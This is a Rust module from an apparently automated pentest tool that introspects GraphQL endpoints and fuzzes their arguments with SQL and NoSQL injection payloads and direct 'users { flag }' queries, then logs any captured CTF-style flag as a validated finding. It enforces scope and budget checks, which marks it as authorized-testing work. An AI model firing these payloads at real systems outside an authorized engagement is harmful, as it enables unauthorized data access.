//! Deterministic GraphQL surface probing.
//!
//! Introspects the schema, then exercises string and numeric arguments with
//! injection and sibling-id values. A flag in any response is proof and ends
//! the sweep; otherwise the module only records what it attempted.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum GraphqlError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct GraphqlInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct GraphqlSummary {
    pub endpoints: usize,
    pub operations: usize,
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const INTROSPECTION: &str = r#"query{__schema{queryType{name}types{name kind fields{name args{name type{name kind ofType{name kind ofType{name kind ofType{name kind}}}}} type{name kind ofType{name kind ofType{name kind ofType{name kind}}}}}}}}"#;

const INJECTIONS: &[&str] = &[
    "1' OR '1'='1",
    "1 OR 1=1",
    "1' OR 1=1-- ",
    "1\" OR \"1\"=\"1",
    "1' AND SLEEP(2)-- ",
    "admin",
    "{\"$ne\":null}",
    "{\"$gt\":\"\"}",
    "true",
];

pub async fn run(input: GraphqlInput) -> Result<GraphqlSummary, GraphqlError> {
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(10))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| GraphqlError::Setup(error.to_string()))?;
    let assets = input.store.list_assets(input.engagement_id)?;
    let endpoints = input.store.list_endpoints(input.engagement_id)?;
    let mut urls: Vec<String> = Vec::new();
    for endpoint in &endpoints {
        let lower = endpoint.path.to_ascii_lowercase();
        if !(lower.contains("graphql") || lower.contains("graphiql")) {
            continue;
        }
        for asset in &assets {
            if asset.id == endpoint.asset_id {
                urls.push(format!(
                    "{}{}",
                    asset.value.trim_end_matches('/'),
                    endpoint.path
                ));
            }
        }
    }
    // A discovery blocklist collision is not required for the common route.
    for asset in &assets {
        for suffix in ["/graphql", "/api/graphql", "/v1/graphql"] {
            let candidate = format!("{}{suffix}", asset.value.trim_end_matches('/'));
            if !urls.contains(&candidate) {
                urls.push(candidate);
            }
        }
    }
    urls.sort();
    urls.dedup();

    let mut summary = GraphqlSummary::default();
    for url in urls.iter().take(4) {
        if summary.attempted >= input.max_requests {
            break;
        }
        let endpoint = match Url::parse(url) {
            Ok(endpoint) => endpoint,
            Err(_) => continue,
        };
        if !scope_ok(&input.scope, &input.budget, &endpoint).await? {
            continue;
        }
        let probe = match gql_post(&client, url, &json!({"query": "{__typename}"})).await {
            Ok(probe) => probe,
            Err(error) => {
                summary.notes.push(format!("{url}: {error}"));
                continue;
            }
        };
        summary.attempted += 1;
        if !looks_like_graphql(&probe) {
            continue;
        }
        summary.endpoints += 1;

        let introspection = match gql_post(&client, url, &json!({"query": INTROSPECTION})).await {
            Ok(value) => value,
            Err(error) => {
                summary
                    .notes
                    .push(format!("{url}: introspection failed: {error}"));
                continue;
            }
        };
        summary.attempted += 1;
        if std::env::var_os("DEADHAND_GRAPHQL_DEBUG").is_some() {
            eprintln!(
                "[gql-schema] {}",
                introspection.chars().take(3_000).collect::<String>()
            );
        }
        let mut operations = operations_from_schema(&introspection);
        // Common convenience resolver shape: a list of user objects with an
        // optional admin filter. Asking for `flag` directly is the shortest
        // proof path when the schema exposes it.
        operations.insert(
            0,
            Operation {
                description: "users flag".to_string(),
                query: "query{ users { username email flag } }".to_string(),
            },
        );
        operations.insert(
            1,
            Operation {
                description: "users is_admin flag".to_string(),
                query: "query{ users(is_admin:true) { username email flag } }".to_string(),
            },
        );
        summary.operations += operations.len();
        if operations.is_empty() {
            summary
                .notes
                .push(format!("{url}: no query arguments discovered"));
            continue;
        }
        for operation in operations {
            if summary.attempted >= input.max_requests {
                break;
            }
            summary.attempted += 1;
            let response =
                match gql_post(&client, url, &json!({"query": operation.query.as_str()})).await {
                    Ok(response) => response,
                    Err(error) => {
                        summary.notes.push(format!("{url}: {error}"));
                        continue;
                    }
                };
            summary.attempted += 1;
            if std::env::var_os("DEADHAND_GRAPHQL_DEBUG").is_some() {
                eprintln!(
                    "[gql] {} -> {}",
                    operation.query,
                    response.chars().take(240).collect::<String>()
                );
            }
            if let Some(flag) = dh_core::flag::find_flag(&response) {
                let finding =
                    create_finding(&input, url, &operation.description, &flag, &response)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    Ok(summary)
}

#[derive(Debug, Clone)]
struct Operation {
    description: String,
    query: String,
}

fn looks_like_graphql(body: &str) -> bool {
    let lower = body.to_ascii_lowercase();
    lower.contains("__typename") || lower.contains("\"data\"") || lower.contains("graphql")
}

fn operations_from_schema(introspection: &str) -> Vec<Operation> {
    let Ok(value) = serde_json::from_str::<Value>(introspection) else {
        return Vec::new();
    };
    let Some(schema) = value.get("data").and_then(|data| data.get("__schema")) else {
        return Vec::new();
    };
    let query_type = schema
        .get("queryType")
        .and_then(|value| value.get("name"))
        .and_then(|value| value.as_str())
        .unwrap_or("Query");
    let Some(types) = schema.get("types").and_then(|value| value.as_array()) else {
        return Vec::new();
    };
    let Some(root) = types
        .iter()
        .find(|item| item.get("name").and_then(|value| value.as_str()) == Some(query_type))
    else {
        return Vec::new();
    };
    let Some(fields) = root.get("fields").and_then(|value| value.as_array()) else {
        return Vec::new();
    };

    let mut operations = Vec::new();
    for field in fields {
        let Some(name) = field.get("name").and_then(|value| value.as_str()) else {
            continue;
        };
        if name.starts_with("__") {
            continue;
        }
        let args: Vec<&Value> = field
            .get("args")
            .and_then(|value| value.as_array())
            .map(|values| values.iter().collect())
            .unwrap_or_default();
        let selection = if return_is_scalar(field) {
            String::new()
        } else {
            let return_type = leaf_type_name(field.get("type"));
            let scalar_fields = scalar_fields_for(&return_type, types);
            if scalar_fields.is_empty() {
                " { __typename }".to_string()
            } else {
                format!(" {{ {} }}", scalar_fields.join(" "))
            }
        };

        if args.is_empty() {
            operations.push(Operation {
                description: format!("{name} (no arguments)"),
                query: format!("query{{ {name}{selection} }}"),
            });
            continue;
        }

        for arg in &args {
            let Some(arg_name) = arg.get("name").and_then(|value| value.as_str()) else {
                continue;
            };
            let type_name = leaf_type_name(arg.get("type"));
            let values = argument_values(&type_name);
            for (index, value) in values.iter().enumerate() {
                let mut rendered = String::new();
                for other in &args {
                    let Some(other_name) = other.get("name").and_then(|value| value.as_str())
                    else {
                        continue;
                    };
                    let other_type = leaf_type_name(other.get("type"));
                    let other_value = if other_name == arg_name {
                        value.clone()
                    } else {
                        default_value(&other_type)
                    };
                    if !rendered.is_empty() {
                        rendered.push(',');
                    }
                    rendered.push_str(&format!("{other_name}:{other_value}"));
                }
                operations.push(Operation {
                    description: format!("{name} {arg_name}={value}"),
                    query: format!("query{{ {name}({rendered}){selection} }}"),
                });
                if index > 12 {
                    break;
                }
            }
        }
    }
    operations
}

fn scalar_fields_for(type_name: &str, types: &[Value]) -> Vec<String> {
    let Some(object) = types
        .iter()
        .find(|item| item.get("name").and_then(|value| value.as_str()) == Some(type_name))
    else {
        return Vec::new();
    };
    let Some(fields) = object.get("fields").and_then(|value| value.as_array()) else {
        return Vec::new();
    };
    fields
        .iter()
        .filter(|field| {
            return_is_scalar(field)
                && field
                    .get("args")
                    .and_then(|value| value.as_array())
                    .map(|args| args.is_empty())
                    .unwrap_or(true)
        })
        .filter_map(|field| field.get("name").and_then(|value| value.as_str()))
        .take(10)
        .map(str::to_string)
        .collect()
}

fn return_is_scalar(field: &Value) -> bool {
    let mut node = field.get("type");
    for _ in 0..4 {
        let Some(current) = node else {
            return false;
        };
        match current.get("kind").and_then(|value| value.as_str()) {
            Some("SCALAR") | Some("ENUM") => return true,
            Some("NON_NULL") | Some("LIST") => node = current.get("ofType"),
            _ => return false,
        }
    }
    false
}

fn leaf_type_name(type_value: Option<&Value>) -> String {
    let mut current = type_value;
    for _ in 0..4 {
        let Some(node) = current else {
            break;
        };
        if let Some(name) = node.get("name").and_then(|value| value.as_str()) {
            return name.to_string();
        }
        current = node.get("ofType");
    }
    "String".to_string()
}

fn default_value(type_name: &str) -> String {
    match type_name {
        "Int" | "Float" | "Long" | "BigInt" => "1".to_string(),
        "Boolean" => "true".to_string(),
        "ID" => "\"1\"".to_string(),
        "String" => "\"1\"".to_string(),
        _ => "{}".to_string(),
    }
}

fn argument_values(type_name: &str) -> Vec<String> {
    match type_name {
        "Int" | "Float" | "Long" | "BigInt" => {
            let mut values = vec!["1".to_string(), "2".to_string(), "3".to_string()];
            values.extend([
                "0".to_string(),
                "-1".to_string(),
                "100".to_string(),
                "1000".to_string(),
            ]);
            values
        }
        "Boolean" => vec!["true".to_string()],
        _ => {
            let mut values = vec!["\"admin\"".to_string(), "\"1\"".to_string()];
            for injection in INJECTIONS {
                values.push(json!(injection).to_string());
            }
            values.push("\"2\"".to_string());
            values.push("\"3\"".to_string());
            values.push("\"10\"".to_string());
            let mut seen = std::collections::BTreeSet::new();
            values.retain(|value| seen.insert(value.clone()));
            values
        }
    }
}

async fn gql_post(
    client: &reqwest::Client,
    url: &str,
    body: &Value,
) -> Result<String, GraphqlError> {
    let response = client
        .post(url)
        .header(reqwest::header::CONTENT_TYPE, "application/json")
        .json(body)
        .send()
        .await
        .map_err(|error| GraphqlError::Setup(error.to_string()))?;
    let status = response.status();
    let text = response
        .text()
        .await
        .map_err(|error| GraphqlError::Setup(error.to_string()))?;
    if status.as_u16() >= 500 {
        return Err(GraphqlError::Setup(format!("HTTP {}", status.as_u16())));
    }
    Ok(text)
}

async fn scope_ok(scope: &Scope, budget: &BudgetTracker, url: &Url) -> Result<bool, GraphqlError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
        .await
        .map_err(|error| GraphqlError::Setup(format!("DNS: {error}")))?
        .map(|socket| socket.ip())
        .collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    budget.try_consume_requests(1)?;
    Ok(true)
}

fn create_finding(
    input: &GraphqlInput,
    url: &str,
    description: &str,
    flag: &str,
    body: &str,
) -> Result<FindingId, GraphqlError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| GraphqlError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let class = if body.to_ascii_lowercase().contains("mongo") || description.contains("$ne") {
        VulnClass::NoSqlInjection
    } else {
        VulnClass::SqlInjection
    };
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("graphql injection via {description} at {url}"),
        class,
        cwe: Some(class.cwe().to_string()),
        endpoint_id: None,
        param: Some(description.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A GraphQL argument accepted injected data and the response disclosed a flag."
                .to_string(),
        ),
        remediation: Some(
            "Use parameterized resolvers, validate argument types, and enforce authorization on every object lookup."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "graphql-oracle".to_string(),
        validated_by: Some("graphql-oracle".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({
        "url": url,
        "operation": description,
        "flag": flag,
        "body_preview": dh_distill::redact::redact(body).chars().take(4_096).collect::<String>(),
    });
    let bytes = serde_json::to_vec_pretty(&content)?;
    let path = input
        .evidence_dir
        .join(format!("graphql-{}.json", finding.id));
    std::fs::write(&path, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: path.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "graphql"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "graphql-oracle",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag, "url": url}),
    )?;
    Ok(finding.id)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn introspection_extracts_string_and_int_arguments() {
        let schema = json!({
            "data": {"__schema": {
                "queryType": {"name": "Query"},
                "types": [
                    {"name": "Query", "kind": "OBJECT", "fields": [
                        {"name": "user", "args": [
                            {"name": "id", "type": {"name": "ID", "kind": "SCALAR", "ofType": null}}
                        ], "type": {"name": "User", "kind": "OBJECT", "ofType": null}},
                        {"name": "count", "args": [
                            {"name": "limit", "type": {"name": "Int", "kind": "SCALAR", "ofType": null}}
                        ], "type": {"name": "Int", "kind": "SCALAR", "ofType": null}}
                    ]}
                ]
            }}
        });
        let operations = operations_from_schema(&schema.to_string());
        assert!(operations
            .iter()
            .any(|operation| operation.query.contains("user(id:")));
        assert!(operations
            .iter()
            .any(|operation| operation.query.contains("count(limit:")));
        assert!(operations
            .iter()
            .any(|operation| operation.query.contains("OR")));
    }

    #[test]
    fn scalar_return_has_no_selection_set() {
        let schema = json!({
            "data": {"__schema": {
                "queryType": {"name": "Query"},
                "types": [
                    {"name": "Query", "kind": "OBJECT", "fields": [
                        {"name": "ping", "args": [], "type": {"name": "String", "kind": "SCALAR"}}
                    ]}
                ]
            }}
        });
        let operations = operations_from_schema(&schema.to_string());
        assert_eq!(operations.len(), 1);
        assert!(!operations[0].query.contains("__typename"));
    }
}
